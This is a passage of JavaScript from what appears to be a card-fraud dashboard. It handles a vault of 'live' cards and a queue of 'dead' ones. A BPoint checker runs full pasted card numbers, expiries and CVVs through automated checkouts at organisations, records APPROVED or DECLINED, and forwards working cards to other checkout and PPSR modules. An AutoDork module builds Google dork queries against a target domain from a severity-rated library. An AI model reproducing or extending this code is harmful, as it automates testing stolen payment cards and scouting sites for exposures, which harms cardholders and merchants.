                    showToast(d.error || 'Export failed', '❌');
                }
            } catch (e) {
                showToast('Export failed', '❌');
            }
        });
    }

    if (btnVaultClear) {
        btnVaultClear.addEventListener('click', async () => {
            if (!confirm('Clear all live cards from vault?')) return;
            haptic();
            try {
                await fetch('/api/cards/vault', { method: 'DELETE' });
                fetchVault();
                showToast('Vault cleared', '🗑️', 2000);
            } catch (e) { showToast('Failed to clear vault', '❌'); }
        });
    }

    // ── PPSR Dead Card Queue ──
    const ppsrQueueTableBody = document.getElementById('ppsr-queue-table-body');
    const ppsrQueueCountBadge = document.getElementById('ppsr-queue-count-badge');
    const btnPpsrViewQueue = document.getElementById('btn-ppsr-view-queue');
    const btnPpsrClearQueue = document.getElementById('btn-ppsr-clear-queue');
    let ppsrQueueVisible = false;

    async function fetchPpsrQueue() {
        if (!ppsrQueueTableBody) return;
        try {
            const res = await fetch('/api/ppsr/card-queue');
            const d = await res.json();
            const cards = d.cards || [];
            if (ppsrQueueCountBadge) ppsrQueueCountBadge.textContent = d.count || 0;
            if (!ppsrQueueVisible || cards.length === 0) {
                ppsrQueueTableBody.innerHTML = `<tr><td colspan="3" class="table-empty">${cards.length === 0 ? 'No dead cards queued.' : 'Click View to expand.'}</td></tr>`;
                return;
            }
            ppsrQueueTableBody.innerHTML = '';
            [...cards].reverse().forEach(c => {
                const tr = document.createElement('tr');
                const last4 = (c.number || '').slice(-4);
                const expiry = `${c.expiry_month || ''}/${c.expiry_year || ''}`;
                tr.innerHTML = `<td class="code" style="font-size:0.8rem;">****${last4}</td><td class="code">${expiry}</td><td class="code" style="font-size:0.72rem;">•••</td>`;
                ppsrQueueTableBody.appendChild(tr);
            });
        } catch (e) { console.error('PPSR queue fetch error', e); }
    }

    if (btnPpsrViewQueue) {
        btnPpsrViewQueue.addEventListener('click', () => {
            haptic();
            ppsrQueueVisible = !ppsrQueueVisible;
            btnPpsrViewQueue.textContent = ppsrQueueVisible ? '🙈 Hide' : '👁️ View';
            fetchPpsrQueue();
        });
    }

    if (btnPpsrClearQueue) {
        btnPpsrClearQueue.addEventListener('click', async () => {
            if (!confirm('Clear all dead cards from PPSR queue?')) return;
            haptic();
            try {
                await fetch('/api/ppsr/clear-queue', { method: 'POST' });
                fetchPpsrQueue();
                showToast('PPSR queue cleared', '🗑️', 2000);
            } catch (e) { showToast('Failed to clear PPSR queue', '❌'); }
        });
    }

    // ── BPoint Checker ──
    const btnBpointStart = document.getElementById('btn-bpoint-start');
    const btnBpointStop = document.getElementById('btn-bpoint-stop');
    const btnBpointLoadCards = document.getElementById('btn-bpoint-load-cards');
    const bpointCardsQueueInput = document.getElementById('bpoint-cards-queue-input');
    const bpointCardsQueueBody = document.getElementById('bpoint-cards-queue-body');
    const bpointStatusText = document.getElementById('bpoint-status-text');
    const bpointProgressText = document.getElementById('bpoint-progress-text');
    const bpointProgressBar = document.getElementById('bpoint-progress-bar');
    const bpointCurrentText = document.getElementById('bpoint-current-text');
    const bpointEtaText = document.getElementById('bpoint-eta');
    const bpointResultsBody = document.getElementById('bpoint-results-body');
    const bpointLogsBody = document.getElementById('bpoint-logs-body');
    let bpointPoll = null;

    if (bpointCardsQueueInput) {
        bpointCardsQueueInput.addEventListener('paste', () => {
            setTimeout(() => {
                const cards = extractCardsFromText(bpointCardsQueueInput.value);
                if (cards.length > 0) {
                    bpointCardsQueueInput.value = cards.map(c => `${c.cardholder_name}|${c.card_number}|${c.expiry_month}|${c.expiry_year}|${c.cvv}`).join('\n');
                    showToast(`Extracted ${cards.length} BPoint card(s)`, '💳', 2000);
                }
            }, 0);
        });
    }

    function parseBpointCardsQueue(text) {
        if (!text) return [];
        const cards = extractCardsFromText(text);
        return cards.map((c, i) => ({
            id: i,
            holderName: c.cardholder_name,
            number: c.card_number,
            mm: c.expiry_month,
            yy: c.expiry_year,
            cvv: c.cvv,
            status: 'PENDING'
        }));
    }

    function renderBpointCardQueue(cards) {
        if (!bpointCardsQueueBody) return;
        if (!cards || cards.length === 0) {
            bpointCardsQueueBody.innerHTML = '<tr><td colspan="4" class="table-empty">No cards loaded.</td></tr>';
            return;
        }
        bpointCardsQueueBody.innerHTML = '';
        cards.forEach((card, i) => {
            const tr = document.createElement('tr');
            tr.id = `bpoint-card-queue-row-${i}`;
            const safe = card.number ? card.number.slice(-4) : '****';
            tr.innerHTML = `<td class="code" style="font-size:0.75rem;">${safe}</td><td class="code">${card.mm}/${card.yy}</td><td id="bpoint-card-queue-status-${i}"><span class="badge">PENDING</span></td><td class="text-muted">${card.holderName || 'Unknown'}</td>`;
            bpointCardsQueueBody.appendChild(tr);
        });
    }

    async function loadBpointCardsQueue() {
        if (!bpointCardsQueueInput) return [];
        const cards = parseBpointCardsQueue(bpointCardsQueueInput.value);
        if (cards.length === 0) {
            showToast('No valid cards in queue', '⚠️');
            return [];
        }
        try {
            const res = await fetch('/api/bpoint/load-cards', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ cards })
            });
            const d = await res.json();
            if (d.success) {
                renderBpointCardQueue(cards);
                showToast(`${d.count} BPoint cards queued`, '💳');
            } else {
                showToast(d.error || 'Failed to load cards', '⚠️');
            }
            return cards;
        } catch (e) {
            console.error('BPoint load cards', e);
            return [];
        }
    }

    async function pollBpoint() {
        try {
            const res = await fetch('/api/bpoint/status');
            const d = await res.json();

            if (d.is_running) {
                if (btnBpointStart) btnBpointStart.disabled = true;
                if (btnBpointStop) btnBpointStop.disabled = false;
                if (bpointStatusText) bpointStatusText.textContent = 'Running';
                if (bpointStatusText) bpointStatusText.className = 'stat-value text-emerald';
                if (!bpointPoll) bpointPoll = setInterval(pollBpoint, 2500);
            } else {
                if (btnBpointStart) btnBpointStart.disabled = false;
                if (btnBpointStop) btnBpointStop.disabled = true;
                if (bpointStatusText) bpointStatusText.textContent = 'Idle';
                if (bpointStatusText) bpointStatusText.className = 'stat-value text-muted';
                if (bpointPoll) { clearInterval(bpointPoll); bpointPoll = null; }
            }

            const total = d.total || 0;
            const completed = d.completed || 0;
            if (bpointProgressText) bpointProgressText.textContent = `${completed} / ${total}`;
            if (bpointProgressBar && total > 0) bpointProgressBar.style.width = `${(completed / total) * 100}%`;
            if (bpointEtaText && total > 0) {
                const remaining = total - completed;
                if (remaining > 0 && d.is_running) {
                    const etaSeconds = remaining * 25;
                    const m = Math.floor(etaSeconds / 60);
                    const s = Math.floor(etaSeconds % 60);
                    bpointEtaText.textContent = `ETA: ${m}m ${s}s`;
                } else if (completed > 0) {
                    bpointEtaText.textContent = 'ETA: Done';
                } else {
                    bpointEtaText.textContent = 'ETA: —';
                }
            }

            if (d.current && d.current.organisation) {
                if (bpointCurrentText) bpointCurrentText.textContent = `[${d.current.id}] ${d.current.organisation}`;
            } else if (d.is_running) {
                if (bpointCurrentText) bpointCurrentText.textContent = 'Starting…';
            } else {
                if (bpointCurrentText) bpointCurrentText.textContent = '—';
            }

            if (d.logs?.length > 0 && bpointLogsBody) {
                bpointLogsBody.innerHTML = d.logs.map(line => {
                    const lower = line.toLowerCase();
                    let color = '';
                    let prefix = '';
                    if (lower.includes('error') || lower.includes('fail') || lower.includes('exception') || lower.includes('✗')) {
                        color = '#ff5e62'; prefix = '🔴 ';
                    } else if (lower.includes('warning') || lower.includes('warn') || lower.includes('⚠')) {
                        color = '#f1c40f'; prefix = '🟡 ';
                    } else if (lower.includes('success') || lower.includes('✓') || lower.includes('approved')) {
                        color = '#2ecc71'; prefix = '🟢 ';
                    } else if (lower.includes('info') || lower.includes('processing')) {
                        color = '#3498db';
                    }
                    const safeLine = line.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
                    return color ? `<span style="color: ${color};">${prefix}${safeLine}</span>` : safeLine;
                }).join('\n');
                bpointLogsBody.scrollTop = bpointLogsBody.scrollHeight;
            }

            const results = d.results || [];
            if (results.length > 0 && bpointResultsBody) {
                bpointResultsBody.innerHTML = '';
                [...results].reverse().forEach(r => {
                    const tr = document.createElement('tr');
                    const outcome = r.paymentOutcome || r.status;
                    const badge = outcome === 'APPROVED' ? '<span class="badge badge-live">APPROVED</span>' :
                        outcome === 'DECLINED' ? '<span class="badge badge-dead">DECLINED</span>' :
                        outcome === 'BLOCKED' ? '<span class="badge badge-dead">BLOCKED</span>' :
                        outcome === 'ERROR' ? '<span class="badge badge-error">ERROR</span>' :
                        outcome === 'PENDING' ? '<span class="badge badge-running">PENDING</span>' :
                        `<span class="badge badge-running">${outcome}</span>`;
                    const cardIcon = r.cardWorked === true ? '✅' : r.cardWorked === false ? '❌' : '⏳';
                    const details = r.error ? r.error : (r.cardDetails || []).join(', ') || '—';
                    const screenshot = r.screenshotPath ? `<a href="/screenshots/${r.screenshotPath.split('/screenshots/').pop() || ''}" target="_blank" style="text-decoration:none;font-size:1.1rem;" title="View Screenshot">📸</a>` : '—';
                    // Fast-load buttons — only show if full card data is available
                    let fastLoad = '—';
                    if (r.card_number && r.card_number.length >= 4) {
                        fastLoad = `<div style="display:flex; gap:4px; justify-content:center;">
                            <button type="button" onclick="fastLoadCard('wa', '${r.card_number}','${r.card_expiry||''}','${r.card_cvv||''}','${(r.cardholder_name||'').replace(/'/g,"\\'")}','${r.organisation||''}')" style="background:rgba(0,191,255,0.12); border:1px solid rgba(0,191,255,0.25); border-radius:6px; padding:3px 7px; font-size:0.7rem; cursor:pointer; color:var(--cyan);" title="Reload into WA Checkout">🔄WA</button>
                            <button type="button" onclick="fastLoadCard('ppsr', '${r.card_number}','${r.card_expiry||''}','${r.card_cvv||''}','${(r.cardholder_name||'').replace(/'/g,"\\'")}','${r.organisation||''}')" style="background:rgba(255,94,98,0.12); border:1px solid rgba(255,94,98,0.25); border-radius:6px; padding:3px 7px; font-size:0.7rem; cursor:pointer; color:var(--rose);" title="Send to PPSR Check">📋PPSR</button>
                        </div>`;
                    }
                    tr.innerHTML = `<td class="code">${r.id}</td><td style="font-size:0.78rem;max-width:120px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;" title="${r.organisation}">${r.organisation}</td><td>${badge}</td><td style="text-align:center;">${cardIcon}</td><td class="text-secondary" style="font-size:0.78rem;max-width:140px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;" title="${details}">${details}</td><td>${screenshot}</td><td style="white-space:nowrap;">${fastLoad}</td>`;
                    bpointResultsBody.appendChild(tr);
                });
            }
        } catch (e) { console.error('BPoint poll', e); }
    }

    if (btnBpointLoadCards) {
        btnBpointLoadCards.addEventListener('click', async () => {
            haptic();
            await loadBpointCardsQueue();
        });
    }

    if (btnBpointStart) {
        btnBpointStart.addEventListener('click', async () => {
            hapticHeavy();
            try {
                // Ensure cards are loaded before starting
                const cards = parseBpointCardsQueue(bpointCardsQueueInput?.value || '');
                if (cards.length > 0) {
                    const res = await fetch('/api/bpoint/load-cards', {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/json' },
                        body: JSON.stringify({ cards })
                    });
                    const d = await res.json();
                    if (d.success) renderBpointCardQueue(cards);
                }
                const res = await fetch('/api/bpoint/start', { method: 'POST', headers: { 'Content-Type': 'application/json' } });
                if (!res.ok) { showToast('BPoint already running', '⚠️'); return; }
                if (!bpointPoll) bpointPoll = setInterval(pollBpoint, 2500);
                pollBpoint();
                showToast('BPoint checkout started', '🚀', 2500);
            } catch (e) { console.error(e); }
        });
    }

    if (btnBpointStop) {
        btnBpointStop.addEventListener('click', async () => {
            haptic();
            await fetch('/api/bpoint/stop', { method: 'POST' });
            setTimeout(pollBpoint, 800);
            showToast('BPoint stopping…', '🛑', 2500);
        });
    }

    // ── System Logs ──
    const syslogsBody = document.getElementById('syslogs-body');
    const btnRefreshSyslogs = document.getElementById('btn-refresh-syslogs');
    const syslogsLines = document.getElementById('syslogs-lines');

    async function fetchSyslogs() {
        if (!syslogsBody) return;
        const lines = parseInt(syslogsLines?.value, 10) || 100;
        try {
            const res = await fetch(`/api/system-logs?lines=${lines}`);
            const d = await res.json();
            const logs = d.logs || [];
            
            const sourceColors = {
                'CHECKOUT': '#00bfaf',
                'BPOINT': '#9b59b6',
                'REGO': '#3498db',
                'REGO_FINDER': '#3498db',
                'PPSR': '#ff5e62',
                'DASHBOARD': '#7f8c8d',
                'EXECUTION': '#e67e22',
                'PORTBEACON': '#f39c12',
            };

            const formattedHTML = logs.map(line => {
                const lower = line.toLowerCase();
                let color = '';
                let prefix = '';

                // Extract source tag from [SOURCE  ] prefix
                const sourceMatch = line.match(/^\[([A-Z_]+)\s*\]/);
                const sourceTag = sourceMatch ? sourceMatch[1].trim() : '';
                const sourceColor = sourceColors[sourceTag] || null;

                // Level-based coloring
                if (lower.includes('[ai]') || lower.includes('ai assist') || lower.includes('ai:')) {
                    color = '#e056fd';
                    prefix = '🤖 ';
                } else if (lower.includes('error') || lower.includes('fail') || lower.includes('exception') || lower.includes('cannot find')) {
                    color = '#ff5e62';
                    prefix = '🔴 ';
                } else if (lower.includes('warning') || lower.includes('warn')) {
                    color = '#f1c40f';
                    prefix = '🟡 ';
                } else if (lower.includes('hit') || lower.includes('success') || lower.includes('found') || lower.includes('approved')) {
                    color = '#2ecc71';
                    prefix = '🟢 ';
                } else if (lower.includes('info') || lower.includes('worker')) {
                    color = '#3498db';
                }

                const safeLine = line.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");

                // Color the source tag
                if (sourceColor && sourceMatch) {
                    const tagHtml = `<span style="color: ${sourceColor}; font-weight:700;">[${sourceTag}]</span>`;
                    const restOfLine = safeLine.slice(sourceMatch[0].length);
                    if (color) {
                        return `${tagHtml} <span style="color: ${color};">${prefix}${restOfLine}</span>`;
                    }
                    return `${tagHtml}${restOfLine}`;
                }

                if (color) {
                    return `<span style="color: ${color};">${prefix}${safeLine}</span>`;
                }
                return safeLine;
            }).join('\n');
            
            syslogsBody.innerHTML = formattedHTML || 'No logs available.';
            
            // Auto scroll to bottom
            syslogsBody.scrollTop = syslogsBody.scrollHeight;
        } catch (e) {
            syslogsBody.innerHTML = '<span style="color: #ff5e62;">Error loading logs.</span>';
        }
    }

    if (btnRefreshSyslogs) {
        btnRefreshSyslogs.addEventListener('click', () => {
            haptic();
            fetchSyslogs();
            showToast('Logs refreshed', '🔄', 2000);
        });
    }

    // ── Fast Load Card (global, called from result row buttons) ──
    // Exposed on window so inline onclick handlers can call it
    window.fastLoadCard = async function(target, cardNumber, expiry, cvv, holderName, sourceLabel) {
        haptic();

        if (target === 'wa') {
            // Load card into WA Checkout manual intervention fields
            const nameInput = document.getElementById('checkout-card-name');
            const numInput = document.getElementById('checkout-card-num');
            const mmInput = document.getElementById('checkout-card-mm');
            const yyInput = document.getElementById('checkout-card-yy');
            const cvvInput = document.getElementById('checkout-card-cvv');

            if (!numInput) {
                showToast('WA Checkout not loaded — navigate to Checkout module first', '⚠️', 3000);
                return;
            }

            // Parse expiry — could be "MM/YY" or "MM/YYYY"
            let mm = '', yy = '';
            if (expiry && expiry.includes('/')) {
                const parts = expiry.split('/');
                mm = parts[0] || '';
                yy = parts[1] || '';
            }
            // Normalize 4-digit year to 2-digit
            if (yy.length === 4) yy = yy.slice(2);

            nameInput.value = holderName || 'Unknown';
            numInput.value = cardNumber;
            mmInput.value = mm;
            yyInput.value = yy;
            cvvInput.value = cvv || '';

            // Navigate to checkout module if not already there
            const checkoutMod = document.getElementById('mod-checkout');
            if (checkoutMod && !checkoutMod.classList.contains('active')) {
                document.querySelectorAll('.module-view').forEach(m => m.classList.remove('active'));
                checkoutMod.classList.add('active');
                document.querySelectorAll('.nav-item').forEach(n => n.classList.remove('active'));
                const navItem = document.querySelector('[data-nav="checkout"]');
                if (navItem) navItem.classList.add('active');
            }

            showToast(`Card ****${cardNumber.slice(-4)} loaded into WA Checkout${sourceLabel ? ` (${sourceLabel})` : ''}`, '🔄', 3000);
            return;
        }

        if (target === 'ppsr') {
            // Send card to PPSR input queue via API
            try {
                let mm = '', yy = '';
                if (expiry && expiry.includes('/')) {
                    const parts = expiry.split('/');
                    mm = parts[0] || '';
                    yy = parts[1] || '';
                }
                if (yy.length === 4) yy = yy.slice(2);

                const line = `${cardNumber}|${mm}|${yy}|${cvv || ''}`;
                const res = await fetch('/api/ppsr/add-card', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ card: line }),
                });
                const d = await res.json();
                if (d.success) {
                    showToast(`Card ****${cardNumber.slice(-4)} sent to PPSR queue${sourceLabel ? ` (${sourceLabel})` : ''}`, '📋', 3000);
                    // Refresh PPSR queue display if visible
                    if (typeof fetchPpsrQueue === 'function') fetchPpsrQueue();
                } else {
                    showToast(d.error || 'Failed to add card to PPSR', '❌', 3000);
                }
            } catch (e) {
                showToast('Failed to send card to PPSR', '❌', 3000);
            }
            return;
        }
    };

    // ── Initial Load ──
    // Hub only. Module polls and table fetches start when that view opens.

    // ═══════════════════════════════════════════════════════════════
    // AUTODORK — Sub-module Controller
    // ═══════════════════════════════════════════════════════════════

    let dorkAppState = {
      activeTab: 'dork-dashboard',
      targetDomain: '',
      apiKey: localStorage.getItem('ad_api_key') || '',
      cx: localStorage.getItem('ad_cx') || '',
      delay: parseInt(localStorage.getItem('ad_delay')) || 1500,
      scanResults: [],
      isScanning: false,
      charts: {}
    };

    // Pre-load keys into inputs
    const setApiKeyInput = document.getElementById('settings-api-key');
    const setCxInput = document.getElementById('settings-cx');
    const setDelayInput = document.getElementById('settings-delay');
    if (setApiKeyInput) setApiKeyInput.value = dorkAppState.apiKey;
    if (setCxInput) setCxInput.value = dorkAppState.cx;
    if (setDelayInput) setDelayInput.value = dorkAppState.delay;

    // Helper to get combined library (static + custom from localStorage)
    window.getFullDorkLibrary = function() {
      if (typeof dorkLibrary === 'undefined') return [];
      let customs = [];
      try {
        customs = JSON.parse(localStorage.getItem('ad_custom_dorks')) || [];
      } catch (e) {
        customs = [];
      }
      return [...dorkLibrary, ...customs];
    };

    // Sync target domains between inputs
    const targetDomainInput = document.getElementById('target-domain');
    const buildTargetInput = document.getElementById('build-target');
    if (targetDomainInput && buildTargetInput) {
        targetDomainInput.addEventListener('input', () => {
            buildTargetInput.value = targetDomainInput.value;
            window.updateDorkBuilder();
        });
        buildTargetInput.addEventListener('input', () => {
            targetDomainInput.value = buildTargetInput.value;
        });
    }

    // Logger utilities
    window.logDorkMessage = function(msg, type = 'info') {
      const loggerBody = document.getElementById('dork-logs-body');
      if (!loggerBody) return;
      const timeStr = new Date().toLocaleTimeString();
      let color = 'var(--text-secondary)';
      let prefix = '🔵 ';
      
      if (type === 'success') {
        color = '#2ecc71';
        prefix = '🟢 ';
      } else if (type === 'warning') {
        color = '#f1c40f';
        prefix = '🟡 ';
      } else if (type === 'error') {
        color = '#ff5e62';
        prefix = '🔴 ';
      }
      
      if (loggerBody.innerText === 'Waiting to begin scan…' || loggerBody.childElementCount === 0) {
        loggerBody.textContent = '';
      }
      appendTerminalLine(loggerBody, `[${timeStr}] ${prefix}${msg}`, { color });
    };

    window.clearDorkLogs = function() {
      const loggerBody = document.getElementById('dork-logs-body');
      if (loggerBody) loggerBody.innerText = 'Waiting to begin scan…';
    };

    // AutoDork init is deferred until the module opens (Chart.js + dorkLibrary lazy-loaded)
    let dorkModuleInitialized = false;
    async function initDorkModuleOnce() {
        if (dorkModuleInitialized) return;
        try {
            await ensureDorkAssets();
            updateDorkAPIHint();
            initializeDorkLibrary();
            initializeDorkDashboardFilters();
            renderDorkCharts();
            const statTotalDorks = document.getElementById('stat-total-dorks');
            if (statTotalDorks) {
                statTotalDorks.innerText = window.getFullDorkLibrary().length;
            }
            if (typeof window.updateDorkBuilder === 'function') window.updateDorkBuilder();
            dorkModuleInitialized = true;
        } catch (e) {
            console.error('AutoDork initialization error:', e);
        }
    }

    // Tab Navigation for AutoDork
    window.switchDorkTab = function(tabId) {
      dorkAppState.activeTab = tabId;
      
      // Hide all sub-pages under mod-dork
      const modDork = document.getElementById('mod-dork');
      if (modDork) {
          modDork.querySelectorAll('.page').forEach(page => page.classList.remove('active'));
          modDork.querySelectorAll('.nav-links .nav-item').forEach(item => item.classList.remove('active'));
          
          const targetPage = document.getElementById(`${tabId}-page`);
          if (targetPage) targetPage.classList.add('active');
          
          const navIdMap = {
              'dork-dashboard': 'dork-nav-dashboard',
              'dork-builder': 'dork-nav-builder',
              'dork-library': 'dork-nav-library',
              'dork-settings': 'dork-nav-settings'
          };
          const activeNav = document.getElementById(navIdMap[tabId]);
          if (activeNav) activeNav.classList.add('active');
      }
    };

    // Update API Hint Indicator
    function updateDorkAPIHint() {
      const hintEl = document.getElementById('api-status-hint');
      if (!hintEl) return;
      if (dorkAppState.apiKey && dorkAppState.cx) {
        hintEl.innerHTML = "✅ API keys configured. Automated live scanning is enabled.";
        hintEl.style.color = "var(--emerald)";
      } else {
        hintEl.innerHTML = "⚠️ API keys not set. Scan will generate launch links to open tabs manually.";
        hintEl.style.color = "var(--text-secondary)";
      }
    }

    // Settings Controls
    window.saveDorkSettings = function() {
      const apiKeyVal = document.getElementById('settings-api-key')?.value.trim() || '';
      const cxVal = document.getElementById('settings-cx')?.value.trim() || '';
      const delayVal = parseInt(document.getElementById('settings-delay')?.value) || 1500;

      dorkAppState.apiKey = apiKeyVal;
      dorkAppState.cx = cxVal;
      dorkAppState.delay = delayVal;

      localStorage.setItem('ad_api_key', apiKeyVal);
      localStorage.setItem('ad_cx', cxVal);
      localStorage.setItem('ad_delay', delayVal);

      updateDorkAPIHint();
      showToast("AutoDork settings saved.", '⚙️');
    };

    window.resetDorkSettings = function() {
      localStorage.removeItem('ad_api_key');
      localStorage.removeItem('ad_cx');
      localStorage.removeItem('ad_delay');

      dorkAppState.apiKey = '';
      dorkAppState.cx = '';
      dorkAppState.delay = 1500;

      const setApiKey = document.getElementById('settings-api-key');
      const setCx = document.getElementById('settings-cx');
      const setDelay = document.getElementById('settings-delay');
      if (setApiKey) setApiKey.value = '';
      if (setCx) setCx.value = '';
      if (setDelay) setDelay.value = 1500;

      updateDorkAPIHint();
      showToast("AutoDork settings reset.", '🔄');
    };

    // Dork Builder Logic
    window.updateDorkBuilder = function() {
      const target = document.getElementById('build-target')?.value.trim() || '';
      const filetype = document.getElementById('build-filetype')?.value || '';
      const inurl = document.getElementById('build-inurl')?.value.trim() || '';
      const intitle = document.getElementById('build-intitle')?.value.trim() || '';
      const intext = document.getElementById('build-intext')?.value.trim() || '';
      const exclude = document.getElementById('build-exclude')?.value.trim() || '';
      const custom = document.getElementById('build-custom')?.value.trim() || '';

      let queryParts = [];
      if (target) queryParts.push(`site:${target}`);
      if (filetype) queryParts.push(`filetype:${filetype}`);
      if (inurl) queryParts.push(`inurl:${inurl}`);
      if (intitle) queryParts.push(`intitle:"${intitle}"`);
      if (intext) queryParts.push(`intext:"${intext}"`);
      
      if (exclude) {
        const terms = exclude.split(/[,\s]+/).map(t => t.trim()).filter(t => t);
        terms.forEach(term => {
          if (term.startsWith('-')) {
            queryParts.push(term);
          } else {
            queryParts.push(`-${term}`);
          }
        });
      }
      
      if (custom) queryParts.push(custom);

      const finalQuery = queryParts.join(' ') || 'site:example.com';
      const preview = document.getElementById('builder-query-preview');
      if (preview) preview.innerText = finalQuery;
    };

    window.resetDorkBuilder = function() {
      const bTarget = document.getElementById('build-target');
      const bFiletype = document.getElementById('build-filetype');
      const bInurl = document.getElementById('build-inurl');
      const bIntitle = document.getElementById('build-intitle');
      const bIntext = document.getElementById('build-intext');
      const bExclude = document.getElementById('build-exclude');
      const bCustom = document.getElementById('build-custom');
      if (bTarget) bTarget.value = '';
      if (bFiletype) bFiletype.value = '';
      if (bInurl) bInurl.value = '';
      if (bIntitle) bIntitle.value = '';
      if (bIntext) bIntext.value = '';
      if (bExclude) bExclude.value = '';
      if (bCustom) bCustom.value = '';
      window.updateDorkBuilder();
    };

    window.launchDorkBuilderQuery = function() {
      const preview = document.getElementById('builder-query-preview');
      if (!preview) return;
      const query = preview.innerText;
      const searchUrl = `https://www.google.com/search?q=${encodeURIComponent(query)}`;
      window.open(searchUrl, '_blank');
    };

    // Copy Text utility
    window.copyDorkText = function(elementId) {
      const el = document.getElementById(elementId);
      if (!el) return;
      const text = el.innerText;
      navigator.clipboard.writeText(text).then(() => {
        showToast("Copied query to clipboard!", '📋');
      }).catch(err => {
        console.error("Failed to copy:", err);
      });
    };

    // Custom Dork Template Helpers
    window.toggleAddCustomDorkForm = function(show) {
      const form = document.getElementById('add-custom-dork-form');
      if (form) form.style.display = show ? 'block' : 'none';
      if (!show) {
        const cTitle = document.getElementById('custom-dork-title');
        const cQuery = document.getElementById('custom-dork-query');
        const cDesc = document.getElementById('custom-dork-desc');
        if (cTitle) cTitle.value = '';
        if (cQuery) cQuery.value = '';
        if (cDesc) cDesc.value = '';
      }
    };

    window.saveCustomDork = function() {
      const title = document.getElementById('custom-dork-title')?.value.trim() || '';
      const category = document.getElementById('custom-dork-category')?.value || 'Custom Dorks';
      const severity = document.getElementById('custom-dork-severity')?.value || 'Medium';
      const query = document.getElementById('custom-dork-query')?.value.trim() || '';
      const description = document.getElementById('custom-dork-desc')?.value.trim() || '';

      if (!title || !query) {
        showToast("Title and Query fields are required!", '⚠️');
        return;
      }

      const newDork = {
        id: `custom_${Date.now()}`,
        category,
        title,
        query,
        description,
        severity,
        isCustom: true
      };

      try {
        let customs = JSON.parse(localStorage.getItem('ad_custom_dorks')) || [];
        customs.push(newDork);
        localStorage.setItem('ad_custom_dorks', JSON.stringify(customs));
        
        showToast("Custom template saved!", '➕');
        window.toggleAddCustomDorkForm(false);
        
        initializeDorkLibrary();
        initializeDorkDashboardFilters();
        if (statTotalDorks) statTotalDorks.innerText = window.getFullDorkLibrary().length;
        updateDorkCharts();
      } catch (e) {
        console.error(e);
        showToast("Failed to save template.", '❌');
      }
    };

    window.deleteCustomDork = function(dorkId) {
      if (!confirm("Are you sure you want to delete this custom template?")) return;
      try {
        let customs = JSON.parse(localStorage.getItem('ad_custom_dorks')) || [];
        customs = customs.filter(d => d.id !== dorkId);
        localStorage.setItem('ad_custom_dorks', JSON.stringify(customs));
        
        showToast("Template deleted.", '🗑️');
        
        initializeDorkLibrary();
        initializeDorkDashboardFilters();
        if (statTotalDorks) statTotalDorks.innerText = window.getFullDorkLibrary().length;
        updateDorkCharts();
      } catch (e) {
        console.error(e);
      }
    };

    // Dork Library view
    let activeDorkLibraryCategory = 'All';
    function initializeDorkLibrary() {
      const fullLib = window.getFullDorkLibrary();
      if (fullLib.length === 0) return;
      const categories = [...new Set(fullLib.map(item => item.category))];
      const filtersContainer = document.getElementById('library-filters');
      if (!filtersContainer) return;
      
      filtersContainer.innerHTML = '<div class="filter-badge active" onclick="filterDorkLibraryCategory(\'All\')">All</div>';
      
      categories.forEach(cat => {
        const badge = document.createElement('div');
        badge.className = 'filter-badge';
        badge.innerText = cat;
        badge.onclick = () => filterDorkLibraryCategory(cat);
        filtersContainer.appendChild(badge);
      });

      renderDorkLibraryList();
    }

    window.filterDorkLibraryCategory = function(cat) {
      activeDorkLibraryCategory = cat;
      document.querySelectorAll('#library-filters .filter-badge').forEach(b => {
        if (b.innerText === cat) b.classList.add('active');
        else b.classList.remove('active');
      });
      renderDorkLibraryList();
    };

    window.filterDorkLibrary = function() {
      renderDorkLibraryList();
    };

    function renderDorkLibraryList() {
      const container = document.getElementById('library-container');
      if (!container) return;
      const searchVal = document.getElementById('library-search')?.value.toLowerCase() || '';
      
      container.innerHTML = '';
      
      const severityVal = document.getElementById('library-severity-filter')?.value || 'All';
      
      const fullLib = window.getFullDorkLibrary();
      const filtered = fullLib.filter(item => {
        const matchesCategory = activeDorkLibraryCategory === 'All' || item.category === activeDorkLibraryCategory;
        const matchesSeverity = severityVal === 'All' || item.severity === severityVal;
        const matchesSearch = item.title.toLowerCase().includes(searchVal) || 
                              item.query.toLowerCase().includes(searchVal) || 
                              item.description.toLowerCase().includes(searchVal);
        return matchesCategory && matchesSeverity && matchesSearch;
      });

      if (filtered.length === 0) {
        container.innerHTML = `<p style="text-align: center; color: var(--text-secondary); padding: 40px;">No templates match your criteria.</p>`;
        return;
      }

      filtered.forEach(item => {
        const card = document.createElement('div');
        card.className = 'dork-item-card glass';
        
        let deleteBtnHtml = '';
        if (item.isCustom) {
          deleteBtnHtml = `<button class="copy-btn" onclick="deleteCustomDork('${item.id}')" title="Delete custom template" style="color: var(--severity-critical); border: 1px solid rgba(239,68,68,0.2); padding: 4px 6px; border-radius: 4px; display: inline-flex; align-items: center; justify-content: center; width: auto; height: auto;">🗑️</button>`;
        }

        card.innerHTML = `
          <div class="dork-meta">
            <div style="display: flex; align-items: center; gap: 8px;">
              <h3 style="font-size: 1.1rem; font-weight: 700; color: #fff; margin: 0;">${item.title}</h3>
              ${item.isCustom ? '<span style="font-size:0.7rem; background:rgba(59,130,246,0.2); border:1px solid var(--accent-primary); border-radius:4px; padding:2px 6px; color:var(--accent-primary);">User</span>' : ''}
            </div>
            <div style="display: flex; align-items: center; gap: 8px;">
              <span class="severity-badge ${item.severity.toLowerCase()}">${item.severity}</span>
              ${deleteBtnHtml}
            </div>
          </div>
          <p style="color: var(--text-secondary); font-size: 0.9rem; margin-top: 4px;">${item.description}</p>
          <div class="dork-query-container" onclick="event.stopPropagation()">
            <span class="dork-query" id="query-${item.id}">${item.query}</span>
            <button class="copy-btn" onclick="copyDorkText('query-${item.id}')" title="Copy query">
